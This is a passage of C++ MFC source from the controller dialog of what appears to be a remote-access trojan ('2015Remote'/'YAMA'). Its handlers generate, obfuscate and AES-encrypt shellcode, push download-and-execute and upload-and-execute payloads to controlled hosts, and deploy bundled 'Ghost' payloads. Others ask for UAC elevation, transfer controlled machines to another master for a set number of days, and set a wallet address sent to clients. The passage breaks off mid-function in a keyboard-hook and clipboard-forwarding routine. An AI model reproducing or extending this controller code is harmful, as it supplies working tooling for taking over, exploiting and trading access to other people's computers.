void CMy2015RemoteDlg::OnToolGenShellcodeBin()
{
    ObfsBase obfs(false);
    shellcode_process(&obfs, false, ".bin");
}

void CMy2015RemoteDlg::OnObfsShellcodeBin()
{
    Obfs obfs(false);
    shellcode_process(&obfs, false,  ".bin");
}


void CMy2015RemoteDlg::OnShellcodeLoadTest()
{
    if (MessageBoxL(CString(_TR("是否测试 ")) + (sizeof(void*) == 8 ? _TR("64位") : _TR("32位")) +
                            _TR(" Shellcode 二进制文件? 请选择受信任的 bin 文件。") + "\r\n" + _TR("测试未知来源的 Shellcode 可能导致程序崩溃，甚至存在 CC 风险。"),
                            "提示", MB_ICONQUESTION | MB_YESNO) == IDYES) {
        ObfsBase obfs;
        shellcode_process(&obfs, true);
    }
}


void CMy2015RemoteDlg::OnShellcodeObfsLoadTest()
{
    if (MessageBoxL(CString(_TR("是否测试 ")) + (sizeof(void*) == 8 ? _TR("64位") : _TR("32位")) +
                            _TR(" Shellcode 二进制文件? 请选择受信任的 bin 文件。") + "\r\n" + _TR("测试未知来源的 Shellcode 可能导致程序崩溃，甚至存在 CC 风险。"),
                            "提示", MB_ICONQUESTION | MB_YESNO) == IDYES) {
        Obfs obfs;
        shellcode_process(&obfs, true);
    }
}


void CMy2015RemoteDlg::OnShellcodeAesBin()
{
    ObfsAes obfs(false);
    shellcode_process(&obfs, false, ".bin");
}


void CMy2015RemoteDlg::OnShellcodeTestAesBin()
{
    if (MessageBoxL(CString(_TR("是否测试 ")) + (sizeof(void*) == 8 ? _TR("64位") : _TR("32位")) +
                            _TR(" Shellcode 二进制文件? 请选择受信任的 bin 文件。") + "\r\n" + _TR("测试未知来源的 Shellcode 可能导致程序崩溃，甚至存在 CC 风险。"),
                            "提示", MB_ICONQUESTION | MB_YESNO) == IDYES) {
        ObfsAes obfs;
        shellcode_process(&obfs, true);
    }
}

void CMy2015RemoteDlg::OnOnlineAssignTo()
{
    CInputDialog dlg(this);
    dlg.Init(_TR("转移主机(到期自动复原)"), _TR("输入<IP:PORT>地址:"));
    dlg.SetHistoryKey("ShareAddress");
    dlg.Init2(_TR("天数(支持浮点数):"), "30");
    if (dlg.DoModal() != IDOK || dlg.m_str.IsEmpty() || atof(dlg.m_sSecondInput.GetString())<=0)
        return;
    if (dlg.m_str.GetLength() >= 250) {
        MessageBoxL("字符串长度超出[0, 250]范围限制!", "提示", MB_ICONINFORMATION);
        return;
    }
    if (dlg.m_sSecondInput.GetLength() >= 6) {
        MessageBoxL("超出使用时间可输入的字符数限制!", "提示", MB_ICONINFORMATION);
        return;
    }
    CharMsg* buf1 = new CharMsg(dlg.m_str.GetLength() + 1);
    CharMsg* buf2 = new CharMsg(dlg.m_sSecondInput.GetLength() + 1);
    memcpy(buf1->data, dlg.m_str, dlg.m_str.GetLength());
    memcpy(buf2->data, dlg.m_sSecondInput, dlg.m_sSecondInput.GetLength());
    buf1->data[dlg.m_str.GetLength()] = 0;
    buf2->data[dlg.m_sSecondInput.GetLength()] = 0;
    PostMessageA(WM_ASSIGN_CLIENT, (WPARAM)buf1, (LPARAM)buf2);
}

LRESULT CMy2015RemoteDlg::assignFunction(WPARAM wParam, LPARAM lParam, BOOL all)
{
    CharMsg* buf1 = (CharMsg*)wParam, *buf2 = (CharMsg*)lParam;
    int len1 = strlen(buf1->data), len2 = strlen(buf2->data);
    BYTE bToken[_MAX_PATH] = { COMMAND_ASSIGN_MASTER };
    // 目标主机类型
    bToken[1] = SHARE_TYPE_YAMA_FOREVER;
    memcpy(bToken + 2, buf1->data, len1);
    bToken[2 + len1] = ':';
    memcpy(bToken + 2 + len1 + 1, buf2->data, len2);
    all ? SendAllCommand(bToken, sizeof(bToken)) : SendSelectedCommand(bToken, sizeof(bToken));
    if(buf1->needFree) delete buf1;
    if(buf2->needFree) delete buf2;
    return S_OK;
}

LRESULT CMy2015RemoteDlg::AssignClient(WPARAM wParam, LPARAM lParam)
{
    return assignFunction(wParam, lParam, FALSE);
}

LRESULT CMy2015RemoteDlg::AssignAllClient(WPARAM wParam, LPARAM lParam)
{
    return assignFunction(wParam, lParam, TRUE);
}

void CMy2015RemoteDlg::OnNMCustomdrawMessage(NMHDR* pNMHDR, LRESULT* pResult)
{
    LPNMLVCUSTOMDRAW pLVCD = reinterpret_cast<LPNMLVCUSTOMDRAW>(pNMHDR);
    *pResult = 0;

    switch (pLVCD->nmcd.dwDrawStage) {
    case CDDS_PREPAINT:
        *pResult = CDRF_NOTIFYITEMDRAW;
        return;

    case CDDS_ITEMPREPAINT: {
        int nRow = static_cast<int>(pLVCD->nmcd.dwItemSpec);
        int nLastRow = m_CList_Message.GetItemCount() - 1;
        if (nRow == nLastRow && nLastRow >= 0) {
            pLVCD->clrText = RGB(255, 0, 0);
        }
    }
    }
}

void CMy2015RemoteDlg::OnRClickMessage(NMHDR* pNMHDR, LRESULT* pResult)
{
    *pResult = 0;

    CMenu menu;
    menu.CreatePopupMenu();
    menu.AppendMenu(MF_STRING, ID_MSGLOG_DELETE, _TR("删除选中"));
    menu.AppendMenu(MF_STRING, ID_MSGLOG_CLEAR, _TR("清空日志"));

    // 没有选中项时禁用"删除选中"
    if (m_CList_Message.GetSelectedCount() == 0) {
        menu.EnableMenuItem(ID_MSGLOG_DELETE, MF_GRAYED);
    }
    // 列表为空时禁用"清空日志"
    if (m_CList_Message.GetItemCount() == 0) {
        menu.EnableMenuItem(ID_MSGLOG_CLEAR, MF_GRAYED);
    }

    CPoint pt;
    GetCursorPos(&pt);
    menu.TrackPopupMenu(TPM_LEFTALIGN | TPM_RIGHTBUTTON, pt.x, pt.y, this);
}

void CMy2015RemoteDlg::OnMsglogDelete()
{
    // 从后往前删除，避免索引变化
    POSITION pos = m_CList_Message.GetFirstSelectedItemPosition();
    std::vector<int> selected;
    while (pos) {
        selected.push_back(m_CList_Message.GetNextSelectedItem(pos));
    }
    // 倒序删除
    for (auto it = selected.rbegin(); it != selected.rend(); ++it) {
        m_CList_Message.DeleteItem(*it);
    }
}

void CMy2015RemoteDlg::OnMsglogClear()
{
    m_CList_Message.DeleteAllItems();
}


void CMy2015RemoteDlg::OnOnlineAddWatch()
{
    EnterCriticalSection(&m_cs);
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    while (Pos) {
        int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
        context* ctx = GetContextByListIndex(iItem);
        if (!ctx) continue;
        int r = m_ClientMap->GetClientMapInteger(ctx->GetClientID(), MAP_LEVEL);
        m_ClientMap->SetClientMapInteger(ctx->GetClientID(), MAP_LEVEL, ++r >= 4 ? 0 : r);
    }
    m_ClientMap->SaveToFile(GetDbPath());
    LeaveCriticalSection(&m_cs);
}


void CMy2015RemoteDlg::OnNMCustomdrawOnline(NMHDR* pNMHDR, LRESULT* pResult)
{
    LPNMLVCUSTOMDRAW pLVCD = reinterpret_cast<LPNMLVCUSTOMDRAW>(pNMHDR);
    *pResult = 0;

    switch (pLVCD->nmcd.dwDrawStage) {
    case CDDS_PREPAINT:
        *pResult = CDRF_NOTIFYITEMDRAW;
        return;

    case CDDS_ITEMPREPAINT: {
        int nRow = static_cast<int>(pLVCD->nmcd.dwItemSpec);
        EnterCriticalSection(&m_cs);
        context* ctx = nullptr;
        if (nRow >= 0 && nRow < (int)m_FilteredIndices.size()) {
            size_t realIdx = m_FilteredIndices[nRow];
            if (realIdx < m_HostList.size()) {
                ctx = m_HostList[realIdx];
            }
        }
        LeaveCriticalSection(&m_cs);
        if (!ctx) return;
        int r = m_ClientMap->GetClientMapInteger(ctx->GetClientID(), MAP_LEVEL);
        if (r >= 1) pLVCD->clrText = RGB(0, 0, 255); // 字体蓝
        if (r >= 2) pLVCD->clrText = RGB(255, 0, 0); // 字体红
        if (r >= 3) pLVCD->clrTextBk = RGB(255, 160, 160); // 背景红
    }
    }
}


void CMy2015RemoteDlg::OnOnlineRunAsAdmin()
{
    if (MessageBoxL("确定要以管理员权限重新启动目标应用程序吗?\n此操作可能触发 UAC 账户控制。",
                    "提示", MB_ICONQUESTION | MB_YESNO) == IDYES) {
        EnterCriticalSection(&m_cs);
        POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
        while (Pos) {
            int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
            context* ContextObject = GetContextByListIndex(iItem);
            if (!ContextObject) continue;
            BYTE token = CMD_RUNASADMIN;
            ContextObject->Send2Client(&token, sizeof(token));
        }
        LeaveCriticalSection(&m_cs);
    }
}


void CMy2015RemoteDlg::OnMainWallet()
{
    CWalletDlg dlg(this);
    dlg.m_str = CString(m_settings.WalletAddress);
    if (dlg.DoModal() != IDOK || CString(m_settings.WalletAddress) == dlg.m_str)
        return;
    if (dlg.m_str.GetLength() > 470) {
        MessageBoxL("超出钱包地址可输入的字符数限制!", "提示", MB_ICONINFORMATION);
        return;
    }
    strcpy(m_settings.WalletAddress, dlg.m_str);
    THIS_CFG.SetStr("settings", "wallet", m_settings.WalletAddress);
    SendMasterSettings(nullptr, m_settings);
}


void CMy2015RemoteDlg::OnMainNetwork()
{
    CNetworkDlg dlg(this);
    dlg.DoModal();
}


void CMy2015RemoteDlg::OnToolRcedit()
{
    CRcEditDlg dlg;
    dlg.DoModal();
}


void CMy2015RemoteDlg::OnOnlineUninstall()
{
    if (IDYES != MessageBoxL(_T("确定卸载选定的被控程序吗?"), _T("提示"), MB_ICONQUESTION | MB_YESNO))
        return;

    BYTE bToken = TOKEN_UNINSTALL;
    SendSelectedCommand(&bToken, sizeof(BYTE));

    EnterCriticalSection(&m_cs);
    // 收集选中的索引（从大到小排序，避免删除时索引变化问题）
    std::vector<int> selectedItems;
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    while (Pos) {
        selectedItems.push_back(m_CList_Online.GetNextSelectedItem(Pos));
    }
    std::sort(selectedItems.rbegin(), selectedItems.rend());

    for (int iItem : selectedItems) {
        context* ctx = GetContextByListIndex(iItem);
        if (!ctx) continue;

        CString strIP = ctx->GetClientData(ONLINELIST_IP);
        auto tm = ctx->GetAliveTime();
        std::string aliveInfo = tm >= 86400 ? floatToString(tm / 86400.f) + " d" :
                                tm >= 3600 ? floatToString(tm / 3600.f) + " h" :
                                tm >= 60 ? floatToString(tm / 60.f) + " m" : floatToString(tm) + " s";
        RemoveFromHostList(ctx);
        ctx->Destroy();
        strIP += _TR("断开连接");
        ShowMessage(_TR("操作成功"), strIP + "[" + aliveInfo.c_str() + "]");
    }

    // 虚拟列表：重建过滤索引并更新项目计数
    RebuildFilteredIndices();
    m_CList_Online.SetItemCountExV((int)m_FilteredIndices.size(), LVSICF_NOINVALIDATEALL | LVSICF_NOSCROLL);
    {
        CListCtrlEx::ScopedEraseBkgnd scope(m_CList_Online);
        m_CList_Online.RedrawWindow(NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_UPDATENOW);
    }
    LeaveCriticalSection(&m_cs);
}


void CMy2015RemoteDlg::OnOnlinePrivateScreen()
{
    if (!ShouldRemoteControl())
        return;

    std::string masterId = GetPwdHash(), hmac = GetHMAC();

    // 读取壁纸文件（如果有）
    std::vector<BYTE> bmpData;
    if (!m_PrivateScreenWallpaper.IsEmpty()) {
        CFile file;
        if (file.Open(m_PrivateScreenWallpaper, CFile::modeRead | CFile::typeBinary)) {
            ULONGLONG fileSize = file.GetLength();
            if (fileSize > 0 && fileSize < 10 * 1024 * 1024) {  // 限制10MB
                bmpData.resize((size_t)fileSize);
                file.Read(bmpData.data(), (UINT)fileSize);
            }
            file.Close();
        }
    }

    // 构建命令: TOKEN(1) + masterId(64) + hmac(16) + [bmpSize(4) + bmpData(N)]
    size_t totalSize = 1 + 64 + 16;
    if (!bmpData.empty()) {
        totalSize += 4 + bmpData.size();
    }

    std::vector<BYTE> buffer(totalSize);
    buffer[0] = TOKEN_PRIVATESCREEN;
    memcpy(buffer.data() + 1, masterId.c_str(), masterId.length());
    memcpy(buffer.data() + 1 + masterId.length(), hmac.c_str(), hmac.length());

    if (!bmpData.empty()) {
        DWORD bmpSize = (DWORD)bmpData.size();
        memcpy(buffer.data() + 81, &bmpSize, 4);
        memcpy(buffer.data() + 85, bmpData.data(), bmpData.size());
    }

    SendSelectedCommand(buffer.data(), (ULONG)buffer.size());
}

void CMy2015RemoteDlg::RebuildFilteredIndices()
{
    m_FilteredIndices.clear();
    for (size_t i = 0; i < m_HostList.size(); ++i) {
        context* ctx = m_HostList[i];
        if (!ctx) continue;
        std::string groupName = ctx->GetGroupName();
        // 匹配当前分组：空分组视为 "default"
        if (groupName == m_selectedGroup ||
            (groupName.empty() && m_selectedGroup == "default")) {
            m_FilteredIndices.push_back(i);
        }
    }
}

void CMy2015RemoteDlg::LoadListData(const std::string& group)
{
    m_CList_Online.SetRedraw(FALSE);

    // 重建过滤索引
    RebuildFilteredIndices();

    // 虚拟列表：设置过滤后的项目计数
    m_CList_Online.SetItemCountExV((int)m_FilteredIndices.size(), LVSICF_NOINVALIDATEALL | LVSICF_NOSCROLL);

    m_CList_Online.SetRedraw(TRUE);
    // 临时允许背景擦除，解决残留问题
    {
        CListCtrlEx::ScopedEraseBkgnd scope(m_CList_Online);
        m_CList_Online.RedrawWindow(NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_UPDATENOW);
    }
    CString strStatusMsg;
    strStatusMsg.FormatL("有%d个主机在线", (int)m_FilteredIndices.size());
    strStatusMsg += CString("[Total: ") + std::to_string(m_HostList.size()).c_str() + "]";
    m_StatusBar.SetPaneText(0, strStatusMsg);
}

void CMy2015RemoteDlg::OnSelchangeGroupTab(NMHDR* pNMHDR, LRESULT* pResult)
{
    int nSel = m_GroupTab.GetCurSel();
    TCHAR szText[256] = {};
    TCITEM item = {0};
    item.mask = TCIF_TEXT;
    item.pszText = szText;
    item.cchTextMax = sizeof(szText) / sizeof(TCHAR);

    if (!m_GroupTab.GetItem(nSel, &item)) {
        return;
    }

    EnterCriticalSection(&m_cs);
    m_selectedGroup = szText;
    LoadListData(szText);
    LeaveCriticalSection(&m_cs);

    // 清空搜索缓存，避免切换 Tab 后搜索结果错乱
    if (m_pSearchBar) {
        m_pSearchBar->InvalidateCache();
    }

    *pResult = 0;
}

void RefreshGroupList(context* ctx, void* user)
{
    CString* groupName = (CString*)user;
    ctx->SetGroupName(groupName->GetString());
}

void CMy2015RemoteDlg::OnOnlineRegroup()
{
    CInputDialog dlg(this);
    dlg.Init(_TR("修改分组"), _TR("请输入分组名称:"));
    dlg.SetHistoryKey("GroupName");
    if (IDOK != dlg.DoModal()||dlg.m_str.IsEmpty()) {
        return;
    }
    if (dlg.m_str.GetLength() >= 24) {
        MessageBoxL("分组名称长度不得超过24个字符!", "提示", MB_ICONINFORMATION);
        return;
    }
    BYTE cmd[50] = { CMD_SET_GROUP };
    memcpy(cmd + 1, dlg.m_str, dlg.m_str.GetLength());
    SendSelectedCommand(cmd, sizeof(cmd), RefreshGroupList, &(dlg.m_str));
    CAutoLock lock(m_cs);
    m_selectedGroup = dlg.m_str;
    if (m_GroupList.end() == m_GroupList.find(m_selectedGroup)) {
        m_GroupTab.InsertItem(m_GroupTab.GetItemCount(), m_selectedGroup.c_str());
        m_GroupList.insert(m_selectedGroup);
    }
    // 在 Tab 中直接搜索分组名（Tab 顺序和 set 顺序不一致）
    int tabCount = m_GroupTab.GetItemCount();
    for (int idx = 0; idx < tabCount; ++idx) {
        TCITEM item = {0};
        char szText[256] = {0};
        item.mask = TCIF_TEXT;
        item.pszText = szText;
        item.cchTextMax = sizeof(szText);
        if (!m_GroupTab.GetItem(idx, &item)) continue;
        if (m_selectedGroup == szText) {
            m_GroupTab.SetCurSel(idx);
            NMHDR nmhdr;
            nmhdr.hwndFrom = m_GroupTab.GetSafeHwnd();
            nmhdr.idFrom = m_GroupTab.GetDlgCtrlID();
            nmhdr.code = TCN_SELCHANGE;
            SendMessage(WM_NOTIFY, nmhdr.idFrom, (LPARAM)&nmhdr);
            // SendMessage 会触发 OnSelchangeGroupTab，其中已调用 LoadListData
            return;
        }
    }
    // 未找到匹配的 Tab（不应发生），直接加载数据
    LoadListData(m_selectedGroup);
}


void CMy2015RemoteDlg::MachineManage(MachineCommand type)
{
    if (MessageBoxL("此操作需客户端具有管理员权限，确定继续吗? ", "提示", MB_ICONQUESTION | MB_YESNO) == IDYES) {
        EnterCriticalSection(&m_cs);
        POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
        while (Pos) {
            int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
            context* ContextObject = GetContextByListIndex(iItem);
            if (!ContextObject) continue;
            BYTE token[32] = { TOKEN_MACHINE_MANAGE, type };
            ContextObject->Send2Client(token, sizeof(token));
        }
        LeaveCriticalSection(&m_cs);
    }
}

void CMy2015RemoteDlg::OnMachineLogout()
{
    MachineManage(MACHINE_LOGOUT);
}


void CMy2015RemoteDlg::OnMachineShutdown()
{
    MachineManage(MACHINE_SHUTDOWN);
}


void CMy2015RemoteDlg::OnMachineReboot()
{
    MachineManage(MACHINE_REBOOT);
}


void CMy2015RemoteDlg::OnExecuteDownload()
{
    CInputDialog dlg(this);
    dlg.Init(_TR("下载执行"), _TR("远程下载地址:"));
    auto ip = GetFirstMasterIP(THIS_CFG.GetStr("settings", "master", "127.0.0.1"));
    dlg.m_str = BuildPayloadUrl(ip.c_str(), "example.exe");
    dlg.m_sTipInfo = _TR("请将EXE放在\"Payloads\"目录或输入下载地址。");

    if (dlg.DoModal() != IDOK || dlg.m_str.IsEmpty())
        return;

    CString strUrl = dlg.m_str;
    int nUrlLen = strUrl.GetLength();

    int nPacketSize = 1 + nUrlLen + 1;
    BYTE* pPacket = new BYTE[nPacketSize];

    pPacket[0] = COMMAND_DOWN_EXEC;
    memcpy(pPacket + 1, strUrl.GetBuffer(), nUrlLen);
    pPacket[1 + nUrlLen] = '\0';

    SendSelectedCommand(pPacket, nPacketSize);

    delete[] pPacket;
}

void CMy2015RemoteDlg::OnExecuteUpload()
{
    CFileDialog dlg(TRUE, NULL, NULL, OFN_HIDEREADONLY | OFN_FILEMUSTEXIST,
                    _T("EXE Files (*.exe)|*.exe||"), this);

    if (dlg.DoModal() != IDOK)
        return;

    CString strFilePath = dlg.GetPathName();
    CFile file;

    if (!file.Open(strFilePath, CFile::modeRead | CFile::typeBinary)) {
        MessageBoxL(_TR("无法读取文件!") + "\r\n" + strFilePath, "错误", MB_ICONERROR);
        return;
    }

    DWORD dwFileSize = (DWORD)file.GetLength();
    if (dwFileSize == 0 || dwFileSize > 12 * 1024 * 1024) {
        MessageBoxL("文件为空或超过12MB，无法使用此功能!", "提示", MB_ICONWARNING);
        file.Close();
        return;
    }

    BYTE* pFileData = new BYTE[dwFileSize];
    file.Read(pFileData, dwFileSize);
    file.Close();

    // 命令+大小+内容
    int nPacketSize = 1 + 4 + dwFileSize;
    BYTE* pPacket = new BYTE[nPacketSize];

    pPacket[0] = COMMAND_UPLOAD_EXEC;
    memcpy(pPacket + 1, &dwFileSize, 4);
    memcpy(pPacket + 1 + 4, pFileData, dwFileSize);

    SendSelectedCommand(pPacket, nPacketSize);

    delete[] pFileData;
    delete[] pPacket;
}


void CMy2015RemoteDlg::OnExecuteTestrun()
{
	DWORD dwSize = 0;
    BYTE* buffer = ReadExeFromResource(dwSize, IDR_TESTRUN_X64, CLIENT_TYPE_ONE, Startup_TestRunMsc,
        "YAMA", "ServerD11", COMMAND_UPLOAD_EXEC, 4);
    if (buffer && dwSize > 0) {
        SendSelectedCommand(buffer, 5 + dwSize);
        delete[] buffer;
    } else {
        MessageBoxL("资源文件读取失败!", "错误", MB_ICONERROR);
	}
}

void CMy2015RemoteDlg::OnExecuteGhost()
{
	DWORD dwSize = 0;
    BYTE *buffer = ReadExeFromResource(dwSize, IDR_GHOST_X64, CLIENT_TYPE_ONE, Startup_GhostMsc,
		"YAMA", "ServerDll", COMMAND_UPLOAD_EXEC, 4);
    if (buffer && dwSize > 0) {
        SendSelectedCommand(buffer, 5 + dwSize);
        delete[] buffer;
    } else {
        MessageBoxL("资源文件读取失败!", "错误", MB_ICONERROR);
	}
}

void CMy2015RemoteDlg::OnDestroy()
{
    if (g_hKeyboardHook) {
        UnhookWindowsHookEx(g_hKeyboardHook);
        g_hKeyboardHook = NULL;
    }
    __super::OnDestroy();
}

CString GetClipboardText()
{
    if (!OpenClipboard(nullptr)) return _T("");

    CString strText;

    // 优先获取 Unicode 格式
    HANDLE hData = GetClipboardData(CF_UNICODETEXT);
    if (hData) {
        wchar_t* pszText = static_cast<wchar_t*>(GlobalLock(hData));
        if (pszText) {
#ifdef UNICODE
            strText = pszText;
#else
            // 将 Unicode 转换为多字节（使用系统默认代码页）
            int len = WideCharToMultiByte(CP_ACP, 0, pszText, -1, nullptr, 0, nullptr, nullptr);
            if (len > 0) {
                char* pBuf = strText.GetBuffer(len);
                WideCharToMultiByte(CP_ACP, 0, pszText, -1, pBuf, len, nullptr, nullptr);
                strText.ReleaseBuffer();
            }
#endif
        }
        GlobalUnlock(hData);
    }

    CloseClipboard();
    return strText;
}

void SetClipboardText(const char* utf8Text)
{
    if (!OpenClipboard(nullptr)) return;
    EmptyClipboard();

    // UTF-8 转 Unicode
    int wlen = MultiByteToWideChar(CP_UTF8, 0, utf8Text, -1, nullptr, 0);
    if (wlen > 0) {
        HGLOBAL hGlob = GlobalAlloc(GMEM_MOVEABLE, wlen * sizeof(wchar_t));
        if (hGlob) {
            wchar_t* p = static_cast<wchar_t*>(GlobalLock(hGlob));
            if (p) {
                MultiByteToWideChar(CP_UTF8, 0, utf8Text, -1, p, wlen);
                GlobalUnlock(hGlob);
                SetClipboardData(CF_UNICODETEXT, hGlob);
            } else {
                GlobalFree(hGlob);
            }
        }
    }
    CloseClipboard();
}

CDialogBase* CMy2015RemoteDlg::GetRemoteWindow(HWND hWnd)
{
    if (!::IsWindow(hWnd)) return NULL;
    EnterCriticalSection(&m_cs);
    auto find = m_RemoteWnds.find(hWnd);
    auto ret = find == m_RemoteWnds.end() ? NULL : find->second;
    LeaveCriticalSection(&m_cs);
    return ret;
}

CDialogBase* CMy2015RemoteDlg::GetRemoteWindow(CDialogBase *dlg)
{
    EnterCriticalSection(&m_cs);
    for (auto& pair : m_RemoteWnds) {
        if (pair.second == dlg) {
            LeaveCriticalSection(&m_cs);
            return pair.second;
        }
    }
    LeaveCriticalSection(&m_cs);
    return NULL;
}

void CMy2015RemoteDlg::RemoveRemoteWindow(HWND wnd)
{
    EnterCriticalSection(&m_cs);
    m_RemoteWnds.erase(wnd);
    LeaveCriticalSection(&m_cs);
}

void CMy2015RemoteDlg::CloseRemoteDesktopByClientID(uint64_t clientID)
{
    CScreenSpyDlg* targetDlg = nullptr;
    HWND hWnd = NULL;

    EnterCriticalSection(&m_cs);
    for (auto& pair : m_RemoteWnds) {
        CScreenSpyDlg* dlg = dynamic_cast<CScreenSpyDlg*>(pair.second);
        if (dlg && dlg->GetClientID() == clientID) {
            targetDlg = dlg;
            hWnd = dlg->GetSafeHwnd();
            break;
        }
    }
    LeaveCriticalSection(&m_cs);

    if (targetDlg && hWnd && ::IsWindow(hWnd)) {
        // Use SendMessage for synchronous close to prevent race condition
        // when user reconnects quickly after disconnect
        ::SendMessage(hWnd, WM_CLOSE, 0, 0);
    }
}

void CMy2015RemoteDlg::UpdateActiveRemoteSession(CDialogBase *sess)
{
    EnterCriticalSection(&m_cs);
    m_pActiveSession = sess;
    LeaveCriticalSection(&m_cs);
}

CDialogBase* CMy2015RemoteDlg::GetActiveRemoteSession()
{
    EnterCriticalSection(&m_cs);
    auto sess = m_pActiveSession;
    LeaveCriticalSection(&m_cs);
    return sess;
}

LRESULT CALLBACK CMy2015RemoteDlg::LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (g_2015RemoteDlg == NULL)
        return S_OK;

    if (nCode == HC_ACTION) {
        do {
            static CDialogBase* operateWnd = nullptr;
            static time_t localCtrlCTime = 0;  // 本地 Ctrl+C 时间，用于区分本地/远程复制
			static std::vector<std::string> fileList;
            KBDLLHOOKSTRUCT* pKey = (KBDLLHOOKSTRUCT*)lParam;

            // 系统热键转发：只在远程桌面窗口处于控制模式时才处理
            if (g_2015RemoteDlg->m_bHookWIN) {
                HWND hFore = ::GetForegroundWindow();
                auto screen = (CScreenSpyDlg*)g_2015RemoteDlg->GetRemoteWindow(hFore);
                if (screen && screen->m_bIsCtrl) {
                    // 判断是否是需要转发的系统热键
                    bool bNeedForward = false;
                    if (wParam == WM_SYSKEYDOWN || wParam == WM_SYSKEYUP) {
                        bNeedForward = true;
                    }
                    else if (pKey->vkCode == VK_LWIN || pKey->vkCode == VK_RWIN) {
                        bNeedForward = true;
                    }
                    else if (pKey->vkCode == VK_TAB && (pKey->flags & LLKHF_ALTDOWN)) {
                        bNeedForward = true;
                    }
                    else if (pKey->vkCode == VK_ESCAPE && (pKey->flags & LLKHF_ALTDOWN)) {
                        bNeedForward = true;
                    }
                    else if (pKey->vkCode == VK_ESCAPE &&
                             (GetAsyncKeyState(VK_CONTROL) & 0x8000) &&
                             (GetAsyncKeyState(VK_SHIFT) & 0x8000)) {
                        bNeedForward = true;
                    }
                    else if (pKey->vkCode == VK_ESCAPE && (GetAsyncKeyState(VK_CONTROL) & 0x8000)) {
                        bNeedForward = true;
                    }
                    else if (pKey->vkCode == VK_F12 || pKey->vkCode == VK_F10) {
                        bNeedForward = true;
                    }
                    else if (pKey->vkCode == VK_SNAPSHOT) {
                        bNeedForward = true;
                    }
                    else if (pKey->vkCode == VK_TAB &&
                             (GetAsyncKeyState(VK_LWIN) & 0x8000 || GetAsyncKeyState(VK_RWIN) & 0x8000)) {
                        bNeedForward = true;
                    }
                    if (bNeedForward) {
                        MSG msg = { 0 };
                        msg.hwnd = hFore;
                        msg.message = (UINT)wParam;
                        msg.wParam = pKey->vkCode;
                        msg.lParam = (pKey->scanCode << 16) | 1;

                        if (wParam == WM_KEYUP || wParam == WM_SYSKEYUP) {
                            msg.lParam |= (1 << 31) | (1 << 30);
                        }

                        // 扩展键标志 (bit 24)
                        if (pKey->flags & LLKHF_EXTENDED) {
                            msg.lParam |= (1 << 24);
                        }

                        msg.time = pKey->time;
                        msg.pt.x = 0;
                        msg.pt.y = 0;
                        screen->SendScaledMouseMessage(&msg, false);
                        // 返回 1 阻止本地系统处理
                        return 1;
                    }
                }
            }
            // 只在按下时处理
            if (wParam == WM_KEYDOWN) {
                // 检测 Ctrl+C / Ctrl+X
                static time_t remoteCtrlCTime = 0;  // C2C: 远程 Ctrl+C 时间
                if ((GetAsyncKeyState(VK_CONTROL) & 0x8000) && (pKey->vkCode == 'C' || pKey->vkCode == 'X')) {
                    HWND hFore = ::GetForegroundWindow();
                    operateWnd = g_2015RemoteDlg->GetRemoteWindow(hFore);
                    if (!operateWnd) {
                        localCtrlCTime = time(nullptr);
                        remoteCtrlCTime = 0;  // 清除远程 Ctrl+C 时间
                        int r=0;
						fileList = GetForegroundSelectedFiles(r);
                        // 不再清除活动会话，用 localCtrlCTime 判断即可
                    } else {
                        remoteCtrlCTime = time(nullptr);  // 记录远程 Ctrl+C 时间
                        localCtrlCTime = 0;  // 清除本地 Ctrl+C 时间
                    }
                }
                // 检测 Ctrl+V
                else if ((GetAsyncKeyState(VK_CONTROL) & 0x8000) && pKey->vkCode == 'V') {
                    HWND hFore = ::GetForegroundWindow();
                    CDialogBase* dlg = g_2015RemoteDlg->GetRemoteWindow(hFore);
                    if (dlg && (time(nullptr) - localCtrlCTime < 60)) {
                        if (dlg == operateWnd)break;
                        auto screen = (CScreenSpyDlg*)dlg;
                        if (!screen->m_bIsCtrl) {
                            Mprintf("【Ctrl+V】 [本地 -> 远程] 窗口不是控制状态: %s\n", screen->m_IPAddress);
                            break;
                        }
                        // [1] 本地 -> 远程
                        int result;
                        auto files = GetClipboardFiles(result);
                        if (files.empty()) files = fileList;
                        if (!files.empty()) {
                            // 检查客户端是否支持 V2
                            uint64_t clientID = screen->GetClientID();
                            context* mainCtx = g_2015RemoteDlg->FindHost(clientID);

                            if (mainCtx && SupportsFileTransferV2(mainCtx)) {
                                // V2 传输
                                g_2015RemoteDlg->SendFilesToClientV2(mainCtx, files);
                                Mprintf("【Ctrl+V】 [本地 -> 远程] V2 传输: %zu 个文件\n", files.size());
                            } else {
                                // V1 传输（兼容旧客户端）
                                auto str = BuildMultiStringPath(files);
                                BYTE* szBuffer = new BYTE[81 + str.size()];
                                szBuffer[0] = { COMMAND_GET_FOLDER };
                                std::string masterId = GetPwdHash(), hmac = GetHMAC(100);
                                memcpy((char*)szBuffer + 1, masterId.c_str(), masterId.length());
                                memcpy((char*)szBuffer + 1 + masterId.length(), hmac.c_str(), hmac.length());
                                memcpy(szBuffer + 1 + 80, str.data(), str.size());
                                auto md5 = CalcMD5FromBytes((BYTE*)str.data(), str.size());
                                g_2015RemoteDlg->m_CmdList.PutCmd(md5);
                                dlg->m_ContextObject->Send2Client(szBuffer, 81 + str.size());
                                SAFE_DELETE_ARRAY(szBuffer);
                                Mprintf("【Ctrl+V】 [本地 -> 远程] V1 传输: %s\n", md5.c_str());
                            }
                        } else {
                            CString strText = GetClipboardText();
                            if (!strText.IsEmpty()) {
                                if (strText.GetLength() > 200*1024) {
                                    Mprintf("【Ctrl+V】 从本地拷贝文本到远程失败, 文本太长: %d \n", strText.GetLength());
                                    break;
                                }
                                BYTE* szBuffer = new BYTE[strText.GetLength() + 1];
                                szBuffer[0] = COMMAND_SCREEN_SET_CLIPBOARD;
                                memcpy(szBuffer + 1, strText.GetString(), strText.GetLength());
                                if (dlg->m_ContextObject->Send2Client(szBuffer, strText.GetLength() + 1))
                                    Sleep(100);
                                Mprintf("【Ctrl+V】 从本地拷贝文本到远程 \n");
